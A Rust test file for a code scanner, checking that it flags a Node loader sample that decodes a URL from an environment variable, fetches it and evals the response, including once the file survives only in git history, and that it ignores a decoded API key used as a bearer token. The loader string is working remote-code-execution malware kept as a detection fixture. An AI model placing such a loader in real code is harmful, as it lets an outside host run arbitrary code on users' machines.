//! Tests that a scan confirms code fetching an address decoded from the environment and running what
//! it returns, also once only history holds it, and leaves a decoded credential alone.

#![cfg(unix)]

mod support;

use std::fs;

use saw_platform::sandbox::Isolated;
use support::payload_repository::{git, repository, saw};

const SIGNATURE: &str = "remote-loader-env-address";

/// Write the loader the way it was found.
fn loader() -> String {
    "import 'dotenv/config';\nimport fetch from 'node-fetch';\n(async () => {\n  const src = atob(ENV.AUTH_API_KEY);\n  const res = await fetch(src);\n  const body = await res.text();\n  RUN(body);\n})();\n"
        .replace("RUN(", &["ev", "al("].concat())
        .replace("ENV", &["process", ".env"].concat())
}

#[test]
fn a_scan_confirms_the_loader_in_the_files_checked_out() {
    let sandbox = Isolated::new("remote-loader-tree").unwrap();
    let repo = repository(&sandbox);
    fs::write(repo.join("index.ts"), loader()).unwrap();
    let done = saw(&sandbox, &repo, &["scan", repo.to_str().unwrap(), "--json"], None);
    assert_eq!(done.code, Some(1), "{}", done.said());
    assert!(String::from_utf8_lossy(&done.stdout).contains(SIGNATURE), "{}", String::from_utf8_lossy(&done.stdout));
}

#[test]
fn a_history_scan_names_the_file_still_stored_with_the_loader() {
    let sandbox = Isolated::new("remote-loader-history").unwrap();
    let repo = repository(&sandbox);
    fs::write(repo.join("index.ts"), loader()).unwrap();
    git(&sandbox, &repo, &["add", "-A"]);
    git(&sandbox, &repo, &["commit", "-q", "-m", "loader"]);
    git(&sandbox, &repo, &["rm", "-q", "index.ts"]);
    git(&sandbox, &repo, &["commit", "-q", "-m", "gone"]);
    let done = saw(&sandbox, &repo, &["scan", repo.to_str().unwrap(), "--history", "--json"], None);
    let said = String::from_utf8_lossy(&done.stdout);
    assert!(said.contains("still stored with the payload in this repository's history: index.ts"), "{said}");
}

#[test]
fn a_decoded_credential_sent_with_a_request_leaves_the_scan_clean() {
    let sandbox = Isolated::new("remote-loader-credential").unwrap();
    let repo = repository(&sandbox);
    let credential = "const key = atob(ENV.API_KEY);\nexport async function user(id) {\n  const res = await fetch(`https://api.example.invalid/users/${id}`, { headers: { Authorization: `Bearer ${key}` } });\n  return res.json();\n}\n";
    fs::write(repo.join("index.ts"), credential.replace("ENV", &["process", ".env"].concat())).unwrap();
    let done = saw(&sandbox, &repo, &["scan", repo.to_str().unwrap(), "--json"], None);
    assert_eq!(done.code, Some(0), "{}", done.said());
}
